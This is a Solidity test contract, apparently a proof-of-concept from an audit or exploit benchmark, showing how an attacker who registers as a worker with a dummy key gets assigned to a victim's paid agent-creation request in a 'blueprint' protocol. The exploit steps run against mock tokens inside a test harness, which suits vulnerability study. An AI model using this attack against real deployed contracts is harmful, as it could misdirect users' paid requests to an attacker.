// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L07_r1 is ExhibitHarness {
    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerAttacker(address attacker) private {
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
    }

    function _victimCreates(address victim, address attacker) private returns (bytes32) {
        address[] memory workers = blueprint.getWorkerAddresses();
        require(workers.length > 0, "no workers registered");
        address selected = workers[workers.length - 1];
        assertEq(selected, attacker, "attacker not listed as worker");

        bytes32 pid = keccak256(abi.encodePacked("victim-project", victim));
        vm.prank(victim);
        return blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            selected,
            "https://example.com",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment(victim);
        _registerAttacker(attacker);

        bytes32 reqId = _victimCreates(victim, attacker);

        address feeWallet = blueprint.feeCollectionWalletAddress();
        assertEq(mockToken.balanceOf(feeWallet), 100e18, "fee not forwarded");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not lose funds");

        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(worker, attacker, "attacker not assigned as worker");
    }
}
